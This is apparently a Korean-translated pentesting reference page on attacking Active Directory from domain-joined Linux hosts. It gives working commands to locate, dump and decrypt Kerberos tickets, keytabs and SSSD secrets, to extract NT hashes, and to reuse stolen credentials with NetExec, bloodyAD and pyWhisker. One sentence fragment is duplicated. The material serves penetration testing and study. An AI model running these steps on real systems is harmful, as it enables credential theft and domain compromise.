# <span class="translation-source-anchor" id="linux-active-directory"></span>Linux 액티브 디렉터리

{{#include ../../banners/hacktricks-training.md}}

Linux 머신도 Active Directory 환경에 포함될 수 있습니다.

AD에 포함된 Linux 머신은 **Kerberos 자료를 로컬에 저장**할 수 있습니다. 사용자 ccache, 머신/서비스 keytab, SSSD에서 관리하는 시크릿 등이 이에 해당합니다. 이러한 자료는 일반적인 Kerberos 자격 증명과 마찬가지로 재사용할 수 있습니다. 대부분의 자료를 읽으려면 티켓 소유 사용자이거나 해당 머신의 **root**여야 합니다.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="enumeration"></span>열거

### <span class="translation-source-anchor" id="ad-enumeration-from-linux"></span>Linux에서 AD 열거

Linux(또는 Windows의 bash)에서 AD에 액세스할 수 있다면 [https://github.com/lefayjey/linWinPwn](https://github.com/lefayjey/linWinPwn)를 사용해 AD를 열거해 볼 수 있습니다.

다음 페이지에서 **Linux에서 AD를 열거하는 다른 방법**도 확인할 수 있습니다:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

### FreeIPA

FreeIPA는 주로 **Unix** 환경을 위한 Microsoft Windows **Active Directory**의 오픈 소스 **대안**입니다. Active Directory와 유사한 관리를 위해 완전한 **LDAP 디렉터리**와 MIT **Kerberos** 키 배포 센터를 결합합니다. CA 및 RA 인증서 관리를 위해 Dogtag **인증서 시스템**을 활용하며, 스마트카드를 포함한 **다중 요소** 인증을 지원합니다. SSSD는 Unix 인증 프로세스와 통합됩니다.<sup>[[14]](#references)[[15]](#references)</sup> 자세한 내용은 다음을 참조하세요:


{{#ref}}
../software-information/freeipa-pentesting.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-joined-host-artefacts"></span>도메인에 가입된 호스트의 자료

티켓을 확인하기 전에 **호스트가 AD에 가입된 방식**과 **Kerberos 자료가 실제로 저장된 위치**를 파악하세요. 최신 Linux 호스트에서는 보통 `realmd` + `adcli` + `sssd`를 사용해 처리하며, `/tmp`의 일반 파일만 사용하는 것은 아닙니다.<sup>[[10]](#references)</sup>

```bash
# Is the host joined to a realm/domain?
realm list 2>/dev/null
adcli testjoin 2>/dev/null

# SSSD / Kerberos configuration
grep -R "ad_domain\|krb5_realm\|cache_credentials\|ldap_id_mapping" /etc/sssd/sssd.conf /etc/sssd/conf.d 2>/dev/null
grep -R "default_ccache_name" /etc/krb5.conf /etc/krb5.conf.d 2>/dev/null

# Machine account and local Kerberos artefacts
klist -k /etc/krb5.keytab 2>/dev/null
find /var/lib/sss -maxdepth 3 \( -name '*.ldb' -o -name '.secrets.mkey' -o -name 'ccache_*' \) -ls 2>/dev/null
find /tmp /run/user -maxdepth 2 -name 'krb5cc*' -ls 2>/dev/null
```

이를 통해 호스트가 AD를 신뢰하는지, SSSD가 ID나 티켓을 캐시하는지, 그리고 **머신/서비스 keytab** 또는 **KCM 시크릿**을 악용할 수 있는지 빠르게 파악할 수 있습니다.<sup>[[4]](#references)[[10]](#references)</sup>

`/var/lib/sss/db/cache_*.ldb`는 Kerberos ccache 및 `/var/lib/sss/secrets/secrets.ldb`와 별도로 취급하세요. 도메인에서 `cache_credentials = true`가 설정되어 **있고** 사용자가 이전에 해당 호스트에서 인증한 경우, `cache_*.ldb` 파일에는 오프라인 암호 검증자가 저장될 수 있습니다. 일반적으로 이러한 파일은 권한이 있는 사용자만 읽을 수 있습니다. 캐시 파일이 있거나 설정이 활성화되어 있다는 사실만으로 현재 사용할 수 있는 암호가 존재한다고 단정할 수는 없습니다. 결론을 내리기 전에 도메인별로 실제 적용되는 설정과 캐시된 ID를 확인하세요. [Red Hat의 SSSD 자격 증명 캐시 문서](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/epub/configuring_authentication_and_authorization_in_rhel/overview-single-sign-on_introduction-to-system-authentication)를 참조하세요. Linux와 AD 간의 별도 ID 경계에서는 서비스가 티켓을 수락하고 해당 티켓의 주체를 관련 Unix 계정에 매핑하는 경우에만 [서로 다른 공급업체 간 Kerberos 이름 매핑](https://www.pentestpartners.com/security-blog/a-broken-marriage-abusing-mixed-vendor-kerberos-stacks/)이 중요합니다. 티켓을 수락하고 해당 티켓의 주체를 관련 Unix 계정에 매핑하는 경우에만

`ksu`가 있는 호스트에서는 유효한 Kerberos 주체가 **로컬 대상 계정**에 접근할 수 있지만, root를 포함해 해당 계정이 그 주체를 허용하는 경우에만 가능합니다. [MIT Kerberos 문서](https://web.mit.edu/Kerberos/www/krb5-latest/doc/user/user_commands/ksu.html)에는 대상 계정 홈의 `.k5login` 및 `.k5users` 파일과 두 파일이 모두 없을 때 적용되는 이름 매핑 대체 방식이 설명되어 있습니다. `.k5users`는 `ksu -e`의 명령도 제한할 수 있습니다. 파일 이름만으로는 셸에 접근할 수 있다고 입증되지 않습니다. 정확한 대상 계정, 파일 소유권/권한, 읽을 수 있는 권한 부여 항목, 사용 가능한 Kerberos 자격 증명 및 유효한 매핑 규칙을 확인하세요. root 홈 디렉터리에 접근할 수 없다면 권한 부여 상태는 알 수 없습니다. 수동 열거에서는 티켓을 요청하거나 `ksu`를 실행하지 말고 해당 경로와 권한만 나열해야 합니다.

예약된 백업 작업이 간접적으로 `.k5login` 권한 경계를 만들 수 있습니다. 상위 권한 계정이 하위 사용자가 쓸 수 있는 디렉터리를 자신의 홈 디렉터리로 재귀 복사한다면, 복사에 숨김 파일이 포함되는지, 대상 경로가 해당 계정의 실제 홈 디렉터리인지, 그리고 결과 파일의 소유권이 Kerberos 로그인 서비스에서 허용되는지 확인하세요. 예를 들어 [rsync 문서](https://download.samba.org/pub/rsync/rsync.1.html)에 따르면 `-a --no-owner`는 새 대상 파일의 소유자를 파일을 받는 사용자로 설정합니다. [MIT Kerberos 문서](https://web.mit.edu/kerberos/www/krb5-latest/doc/user/user_config/k5login.html)에서는 해당 사용자의 `.k5login`에 있는 주체가 접근을 허용하는 방식을 설명합니다. 예약 작업의 RunAs ID, 소스에 대한 쓰기 권한, 실제 rsync 옵션, GSSAPI가 활성화된 로그인, 나열된 주체에 대한 유효한 티켓을 확인하세요. 쓰기 가능한 소스 디렉터리나 예약된 rsync 명령만으로는 이 경로가 입증되지 않습니다.

읽을 수 있는 키탭도 주체별로 검토해야 합니다. 관리용으로 보이는 주체가 포함된 키탭이 있다고 해서 관리 권한이 입증되는 것은 아닙니다. 허용되는 주체 작업은 [KDC의 `kadm5.acl` 정책](https://web.mit.edu/Kerberos/www/krb5-1.22/doc/admin/conf_files/kadm5_acl.html)에 따라 결정됩니다. 키탭 접근을 root로 가는 경로로 간주하기 전에 주체, 유효 ACL, 로컬 `ksu` 또는 로그인 권한 부여를 각각 확인하세요. 수동 분류에서는 키를 사용하거나 KDC에 접속하지 않고 키탭 경로와 권한만 나열할 수 있습니다.

## <span class="translation-source-anchor" id="playing-with-tickets"></span>티켓 다루기

### <span class="translation-source-anchor" id="pass-the-ticket"></span>티켓 전달(Pass The Ticket)

이 페이지에서는 Linux 호스트 내부에서 **Kerberos 티켓을 찾을 수 있는 여러 위치**를 살펴봅니다. 다음 페이지에서는 이러한 CCache 티켓 형식을 Kirbi(Windows에서 사용해야 하는 형식)로 변환하는 방법과 PTT 공격을 수행하는 방법을 알아볼 수 있습니다.


{{#ref}}
../../windows-hardening/active-directory-methodology/pass-the-ticket.md
{{#endref}}

**Linux 전용 티켓 수집 워크플로** (`FILE`, `DIR`, `KEYRING`, `KCM`, `/proc` 등)는 전용 페이지를 참조하세요.

{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-linux.md
{{#endref}}

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-tmp"></span>/tmp에서 CCACHE 티켓 재사용

CCACHE 파일은 **Kerberos 자격 증명을 저장하는** 바이너리 형식입니다. `FILE:/tmp/krb5cc_%{uid}`가 여전히 흔히 쓰이지만, 최신 Linux 배포 환경에서는 `DIR:/run/user/%{uid}/krb5cc*`, `KEYRING:persistent:%{uid}` 또는 `KCM:%{uid}`도 사용합니다. 티켓이 `/tmp`에 있다고 가정하기 전에 **`KRB5CCNAME`** 환경 변수와 `default_ccache_name` 설정을 확인하세요.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# Where is the current process reading credentials from?
env | grep KRB5CCNAME
grep -R "default_ccache_name" /etc/krb5.conf /etc/krb5.conf.d 2>/dev/null
klist -l 2>/dev/null

# FILE / DIR caches commonly seen on joined Linux hosts
find /tmp /run/user -maxdepth 2 -name 'krb5cc*' -ls 2>/dev/null

# Prepare to reuse a FILE cache
export KRB5CCNAME=/tmp/krb5cc_1000
klist
```

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-keyring"></span>키링에서 CCACHE 티켓 재사용

**프로세스 메모리에 저장된 Kerberos 티켓은 추출할 수 있습니다**. 특히 시스템에서 ptrace 보호가 비활성화된 경우(`/proc/sys/kernel/yama/ptrace_scope`)가 그렇습니다. 이 용도에 유용한 도구는 [https://github.com/TarlogicSecurity/tickey](https://github.com/TarlogicSecurity/tickey)에서 찾을 수 있으며, 세션에 주입하고 티켓을 `/tmp`에 덤프하여 추출을 용이하게 합니다.<sup>[[1]](#references)[[16]](#references)</sup>

이 도구를 구성하고 사용하려면 다음 단계를 따릅니다:

```bash
git clone https://github.com/TarlogicSecurity/tickey
cd tickey/tickey
make CONF=Release
/tmp/tickey -i
```

이 절차는 여러 세션에 주입을 시도하며, 추출한 티켓을 `/tmp`에 `__krb_UID.ccache`라는 이름 규칙으로 저장해 성공 여부를 나타냅니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-sssd-kcm"></span>SSSD KCM의 CCACHE 티켓 재사용

SSSD는 `/var/lib/sss/secrets/secrets.ldb` 경로에 데이터베이스 사본을 보관합니다. 해당 키는 `/var/lib/sss/secrets/.secrets.mkey` 경로의 숨김 파일에 저장됩니다. 기본적으로 이 키는 **root** 권한이 있어야 읽을 수 있습니다.<sup>[[4]](#references)</sup>

**`SSSDKCMExtractor`** 를 --database 및 --key 매개변수와 함께 실행하면 데이터베이스를 구문 분석하고 **비밀을 복호화**합니다.<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/fireeye/SSSDKCMExtractor
python3 SSSDKCMExtractor.py --database secrets.ldb --key secrets.mkey
```

추출기는 원시 Kerberos JSON 페이로드를 출력합니다. pass-the-cache/pass-the-ticket 작업 전에 이를 사용 가능한 티켓 캐시나 다른 티켓 형식으로 변환해야 합니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="quick-keytab-triage"></span>keytab 빠른 분류

```bash
# Inspect available principals and enctypes
klist -k -e /etc/krb5.keytab

# Request a TGT directly from the keytab
kinit -k -t /etc/krb5.keytab 'host/web01.domain.local@DOMAIN.LOCAL'
klist
```

### <span class="translation-source-anchor" id="extract-accounts-from-etckrb5keytab"></span>/etc/krb5.keytab에서 계정 추출

root 권한으로 실행되는 서비스에 필수적인 서비스 계정 키는 **`/etc/krb5.keytab`** 파일에 안전하게 저장됩니다. 서비스의 비밀번호와 같은 이 키는 엄격히 기밀로 유지해야 합니다.<sup>[[5]](#references)</sup>

keytab 파일의 내용을 검사할 때는 **`klist`** 를 사용할 수 있습니다. Linux에서 `klist -k -K -e`는 주체, 키 버전 번호, 암호화 유형, 원시 키 자료를 출력합니다. 키 유형이 **23 / RC4-HMAC**이면 키 값은 해당 주체의 **NT 해시**이기도 합니다.<sup>[[6]](#references)[[17]](#references)</sup>

```bash
klist -k -K -e /etc/krb5.keytab
# RC4-HMAC entries expose reusable NTLM material; AES entries do not
```

Linux 사용자는 **`KeyTabExtract`** 를 사용해 RC4 HMAC 해시를 추출할 수 있으며, 이를 NTLM 해시 재사용에 활용할 수 있습니다. 단, keytab에 **etype 23 / RC4-HMAC** 자료가 여전히 포함된 경우에만 유용합니다. **AES 전용** 환경에서는 재사용 가능한 NT 해시를 얻지 못할 수도 있지만, Kerberos를 통해 keytab으로 직접 인증할 수는 있습니다.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

```bash
python3 keytabextract.py krb5.keytab
# Expected output varies based on hash availability
```

macOS에서는 **`bifrost`** 를 keytab 파일 분석 도구로 사용할 수 있습니다.<sup>[[8]](#references)</sup>

```bash
./bifrost -action dump -source keytab -path /path/to/your/file
```

추출한 계정 및 해시 정보를 사용하면 **`NetExec`** 과 같은 도구로 서버에 연결할 수 있습니다.<sup>[[9]](#references)</sup>

```bash
# NTLM/RC4 material recovered from etype 23 entries
nxc smb 10.XXX.XXX.XXX -u 'ServiceAccount$' -H "HashPlaceholder" -d "YourDOMAIN"

# Or reuse a Kerberos cache directly
KRB5CCNAME=owned.ccache nxc smb <DC_FQDN> --use-kcache
```

### <span class="translation-source-anchor" id="reuse-the-machine-account-from-etckrb5keytab"></span>`/etc/krb5.keytab`의 컴퓨터 계정 재사용

`realmd`/`adcli`/`sssd`를 사용해 도메인에 가입한 시스템에서 `/etc/krb5.keytab`에는 보통 **컴퓨터 계정**과 하나 이상의 **호스트/서비스 주체**가 포함됩니다. **root** 권한이 있다면 단순히 덤프하지 말고, `klist -k`에 나열된 주체 중 하나를 사용해 TGT를 요청하고 Linux 호스트 자체로 작업하세요.<sup>[[10]](#references)</sup>

```bash
# Identify usable principals first
klist -k /etc/krb5.keytab

# Then request a TGT with one of the listed principals
kinit -k -t /etc/krb5.keytab 'host/web01.domain.local@DOMAIN.LOCAL'
klist

# Validate LDAP / service access using that machine identity
ldapwhoami -Y GSSAPI -H ldap://dc.domain.local
kvno ldap/dc.domain.local
```

이는 특히 **컴퓨터 개체** 자체에 AD에서 위임된 권한이 있거나, 호스트가 **gMSA**와 같은 다른 비밀 정보를 가져올 수 있도록 허용된 경우 유용합니다.<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="reuse-stolen-kerberos-material-with-linux-first-ad-tooling"></span>Linux 중심 AD 도구로 탈취한 Kerberos 자료 재사용

유효한 `ccache` 또는 사용할 수 있는 키탭이 있으면, 먼저 모든 것을 Windows 형식으로 변환하지 않고도 Linux에서 바로 AD를 **직접** 대상으로 작업할 수 있습니다. 최신 도구는 대개 `KRB5CCNAME` / Kerberos 인증을 기본적으로 지원합니다.<sup>[[9]](#references)[[11]](#references)[[12]](#references)</sup>

```bash
# Reuse a stolen cache with bloodyAD for LDAP-side actions
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local get object 'CN=Domain Admins,CN=Users,DC=corp,DC=local'

# Reuse the same cache with pyWhisker when you already have write access
KRB5CCNAME=owned.ccache python3 pywhisker.py -d corp.local -k --dc-ip dc.corp.local \
  --target 'WEB01$' --action list
```

이는 **Linux 침해 후 작업**과 **AD 개체 악용**을 연결하는 좋은 방법입니다. 개체 수준의 악용 경로 자체에 대해서는 다음을 확인하세요:

{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

{{#ref}}
../../windows-hardening/active-directory-methodology/acl-persistence-abuse/shadow-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="linux-gmsa--managed-service-account-artefacts"></span>Linux gMSA / 관리형 서비스 계정 아티팩트

최근 Linux 배포 환경에서는 AD의 **관리형 서비스 계정**을 직접 사용할 수 있습니다. 실제로는 Linux 서버를 침해한 후 호스트 키탭뿐만 아니라 gMSA에서 생성된 **서비스별 키탭**도 발견할 수 있다는 뜻입니다. 일반적으로 살펴볼 위치는 `/etc/gmsad.conf`, 배포 환경별 구성 파일, 그리고 `/etc` 아래의 추가 `*.keytab` 파일입니다.<sup>[[2]](#references)[[13]](#references)</sup>

```bash
# Look for gMSA-related configuration and extra keytabs
grep -R "gMSA_\|principal =\|keytab =" /etc/gmsad.conf /etc/gmsad.d 2>/dev/null
find /etc -maxdepth 2 -name '*.keytab' -ls 2>/dev/null

# Inspect the host keytab and any service keytab you find
klist -kt /etc/krb5.keytab
klist -kt /etc/service.keytab

# If a service/gMSA keytab exists, request a TGT with it
kinit -kt /etc/service.keytab 'svc_web$@DOMAIN.LOCAL'
klist
```

이렇게 하면 Windows 엔드포인트를 **전혀 건드리지 않고도** 해당 gMSA에 연결된 SPN용 Kerberos ID를 재사용할 수 있습니다.<sup>[[13]](#references)</sup> AD에서 더 높은 권한을 얻은 뒤 수행하는 **도메인 측** gMSA/dMSA 악용에 대해서는 다음을 확인하세요:

{{#ref}}
../../windows-hardening/active-directory-methodology/golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Kerberos (II): Kerberos 공격 방법](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [관리형 서비스 계정으로 AD에 액세스하기 – RHEL 시스템을 Active Directory에 직접 통합](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/integrating_rhel_systems_directly_with_windows_active_directory/assembly_accessing-ad-with-a-managed-service-account_integrating-rhel-systems-directly-with-active-directory)
- [3] [Kerberos 환경 변수 – MIT Kerberos 문서](https://web.mit.edu/Kerberos/krb5-latest/doc/user/user_config/kerberos.html)
- [4] [SSSDKCMExtractor](https://github.com/mandiant/SSSDKCMExtractor)
- [5] [keytab – MIT Kerberos 문서](https://web.mit.edu/kerberos/krb5-latest/doc/basic/keytab_def.html)
- [6] [RFC 4757: Microsoft Windows에서 사용하는 RC4-HMAC Kerberos 암호화 유형](https://www.rfc-editor.org/rfc/rfc4757)
- [7] [KeyTabExtract](https://github.com/sosdave/KeyTabExtract)
- [8] [bifrost](https://github.com/its-a-feature/bifrost)
- [9] [Kerberos 사용하기 | NetExec](https://www.netexec.wiki/getting-started/using-kerberos)
- [10] [ID 도메인 검색 및 가입 | Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/windows_integration_guide/realmd-domain)
- [11] [bloodyAD 사용자 안내서](https://github.com/CravateRouge/bloodyAD/wiki/User-Guide)
- [12] [pyWhisker](https://github.com/ShutdownRepo/pywhisker)
- [13] [gmsad](https://github.com/cea-sec/gmsad)
- [14] [소개 | FreeIPA 문서](https://www.freeipa.org/About.html)
- [15] [FreeIPA 4.11.0 릴리스 노트](https://www.freeipa.org/release-notes/4-11-0.html)
- [16] [Yama – Linux 커널 문서](https://docs.kernel.org/admin-guide/LSM/Yama.html)
- [17] [klist – MIT Kerberos 문서](https://web.mit.edu/kerberos/krb5-current/doc/user/user_commands/klist.html)

{{#include ../../banners/hacktricks-training.md}}
